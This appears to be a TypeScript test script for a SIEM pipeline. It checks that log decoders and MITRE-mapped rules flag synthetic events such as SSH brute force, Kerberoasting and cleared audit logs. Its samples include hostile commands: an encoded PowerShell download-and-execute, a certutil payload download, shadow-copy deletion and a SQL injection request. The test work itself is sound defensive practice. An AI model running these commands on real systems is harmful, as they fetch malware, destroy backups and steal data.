// SIEM library pipeline tests: library decoders + MITRE rules evaluated
// through the real engine (normalize -> decoders -> ruleMatches + threshold
// correlation). Run: npx tsx scripts/siem-pipeline-test.ts
// Exits non-zero on any failure. Samples are synthetic log lines written for
// this test -- they are not telemetry and are never persisted.
import { normalizeEvent, applyDecoders, ruleMatches, getField, inferMitre } from '../server/siem/engine';
import { LIBRARY_DECODERS, LIBRARY_RULES } from '../server/siem/packs';
import { regexSafetyError } from '../server/security';

let pass = 0, fail = 0;
function check(name: string, cond: boolean, extra = '') {
  if (cond) { pass++; console.log(`  PASS ${name}`); }
  else { fail++; console.log(`  FAIL ${name} ${extra}`); }
}

function runPipeline(samples: string[]) {
  const decoders = LIBRARY_DECODERS.map((d) => ({ ...d, status: 'Active' }));
  const events = samples.map((message) => {
    const event = normalizeEvent({ message }, { source: 'pipeline-test', instanceId: 'default' });
    applyDecoders(event, decoders as any[]);
    return event;
  });
  return events.map((event) => {
    const alerts: string[] = [];
    for (const rule of LIBRARY_RULES) {
      if (!ruleMatches(rule as any, event)) continue;
      if (rule.threshold?.count > 1) {
        const groupVal = rule.threshold.field ? getField(event, rule.threshold.field) : null;
        const count = events.filter((e) =>
          (!rule.threshold!.field || getField(e, rule.threshold!.field) === groupVal) &&
          ruleMatches(rule as any, e)).length;
        if (count < rule.threshold.count) continue;
      }
      alerts.push(rule.libraryId);
    }
    return { event, alerts };
  });
}

console.log('decoder pack:', LIBRARY_DECODERS.length, 'rule pack:', LIBRARY_RULES.length);
check('decoder pack has >=12 decoders', LIBRARY_DECODERS.length >= 12);
check('rule pack has >=40 rules', LIBRARY_RULES.length >= 40);
check('every rule has MITRE technique', LIBRARY_RULES.every((r) => /^T\d{4}/.test(r.mitre.technique)));
check('all library patterns pass ReDoS safety', [...LIBRARY_DECODERS.flatMap((d) =>
  [d.pattern, ...Object.values(d.extract || {})]), ...LIBRARY_RULES.map((r) => r.condition.value)]
  .every((p) => !p || !regexSafetyError(p)));
check('unique libraryIds', new Set([...LIBRARY_DECODERS, ...LIBRARY_RULES].map((x) => x.libraryId)).size
  === LIBRARY_DECODERS.length + LIBRARY_RULES.length);

// SSH brute force: 5 failures from one IP -> threshold alert; decoder extracts user/ip.
{
  const samples = Array.from({ length: 5 }, (_, i) =>
    `sshd[123]: Failed password for admin from 203.0.113.7 port ${40000 + i} ssh2`);
  const out = runPipeline(samples);
  check('sshd decoder matched', out[0].event.decoderMatched === 'sshd failed password', out[0].event.decoderMatched);
  check('sshd decoder user', out[0].event.user?.name === 'admin');
  check('sshd decoder srcip', out[0].event.source_ip === '203.0.113.7');
  check('ssh brute-force threshold alerts', out.every((o) => o.alerts.includes('rule-ssh-brute-force')));
  const one = runPipeline([samples[0]]);
  check('single failure does not alert (threshold)', !one[0].alerts.includes('rule-ssh-brute-force'));
}
// Root login + sudo
{
  const out = runPipeline([
    'sshd[9]: Accepted password for root from 198.51.100.3 port 22 ssh2',
    'sudo: alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/bin/bash',
  ]);
  check('root login rule', out[0].alerts.includes('rule-ssh-root-login'));
  check('sudo decoder user', out[1].event.user?.name === 'alice');
  check('sudo rule', out[1].alerts.includes('rule-sudo-root'));
}
// Windows events
{
  const fails = Array.from({ length: 5 }, () =>
    'EventID: 4625 Account Name: bob Source Network Address: 203.0.113.9 Logon Type: 3');
  const out = runPipeline([...fails,
    'EventID: 4728 Account Name: mallory',
    'EventID: 1102 audit log was cleared',
    'EventID: 4769 Account Name: svc Ticket Encryption Type: 0x17 RC4',
  ]);
  check('windows decoder eventId', out[0].event.fields.eventId === '4625');
  check('windows brute force', out[0].alerts.includes('rule-win-logon-brute-force'));
  check('priv group add', out[5].alerts.includes('rule-win-priv-group-add'));
  check('audit log cleared', out[6].alerts.includes('rule-audit-log-cleared'));
  check('kerberoast', out[7].alerts.includes('rule-kerberoast'));
}
// Web, cloud, execution, ransomware
{
  const out = runPipeline([
    '203.0.113.5 - - [18/Dec/2026:10:00:00 +0000] "GET /item?id=1 UNION SELECT password FROM users HTTP/1.1" 200 512 "-" "sqlmap/1.7"',
    '{"eventName":"AttachUserPolicy","sourceIPAddress":"198.51.100.8","userIdentity":{"userName":"eve"},"awsRegion":"us-east-1"}',
    'powershell -enc aQBmACAAKABpAGUAeAAgACgAbgBlAHcALQBvAGIAagBlAGMAdAAgAG4AZQB0AC4AdwBlAGIAYwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABzAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwBlAHYAaQBsACcAKQApAA==',
    'vssadmin delete shadows /all /quiet',
    'certutil -urlcache -split -f http://198.51.100.99/payload.exe payload.exe',
  ]);
  check('nginx decoder srcip', out[0].event.source_ip === '203.0.113.5');
  check('sqli rule', out[0].alerts.includes('rule-web-sqli'));
  check('scanner UA rule', out[0].alerts.includes('rule-web-scanner-ua'));
  check('cloudtrail decoder user', out[1].event.user?.name === 'eve');
  check('aws iam rule', out[1].alerts.includes('rule-aws-iam-policy-change'));
  check('powershell encoded rule', out[2].alerts.includes('rule-powershell-encoded'));
  check('shadow copy rule', out[3].alerts.includes('rule-shadow-copy-delete'));
  check('lolbin rule', out[4].alerts.includes('rule-lolbin-download'));
}
// Benign sample: no alerts.
{
  const out = runPipeline(['sshd[1]: Accepted publickey for alice from 192.0.2.10 port 51000 ssh2']);
  check('benign login: decoder matched', out[0].event.decoderMatched === 'sshd accepted login');
  check('benign login: no rule alerts', out[0].alerts.length === 0, out[0].alerts.join(','));
}
// MITRE inference depth
check('inferMitre kerberoast', inferMitre('EventID: 4769 RC4 ticket').technique === 'T1558.003');
check('inferMitre dcsync', inferMitre('EventID: 4662 replication').technique === 'T1003.006');
check('inferMitre unknown is empty', inferMitre('routine health check ok').technique === '');

console.log(`\n${pass} passed, ${fail} failed`);
process.exit(fail ? 1 : 0);
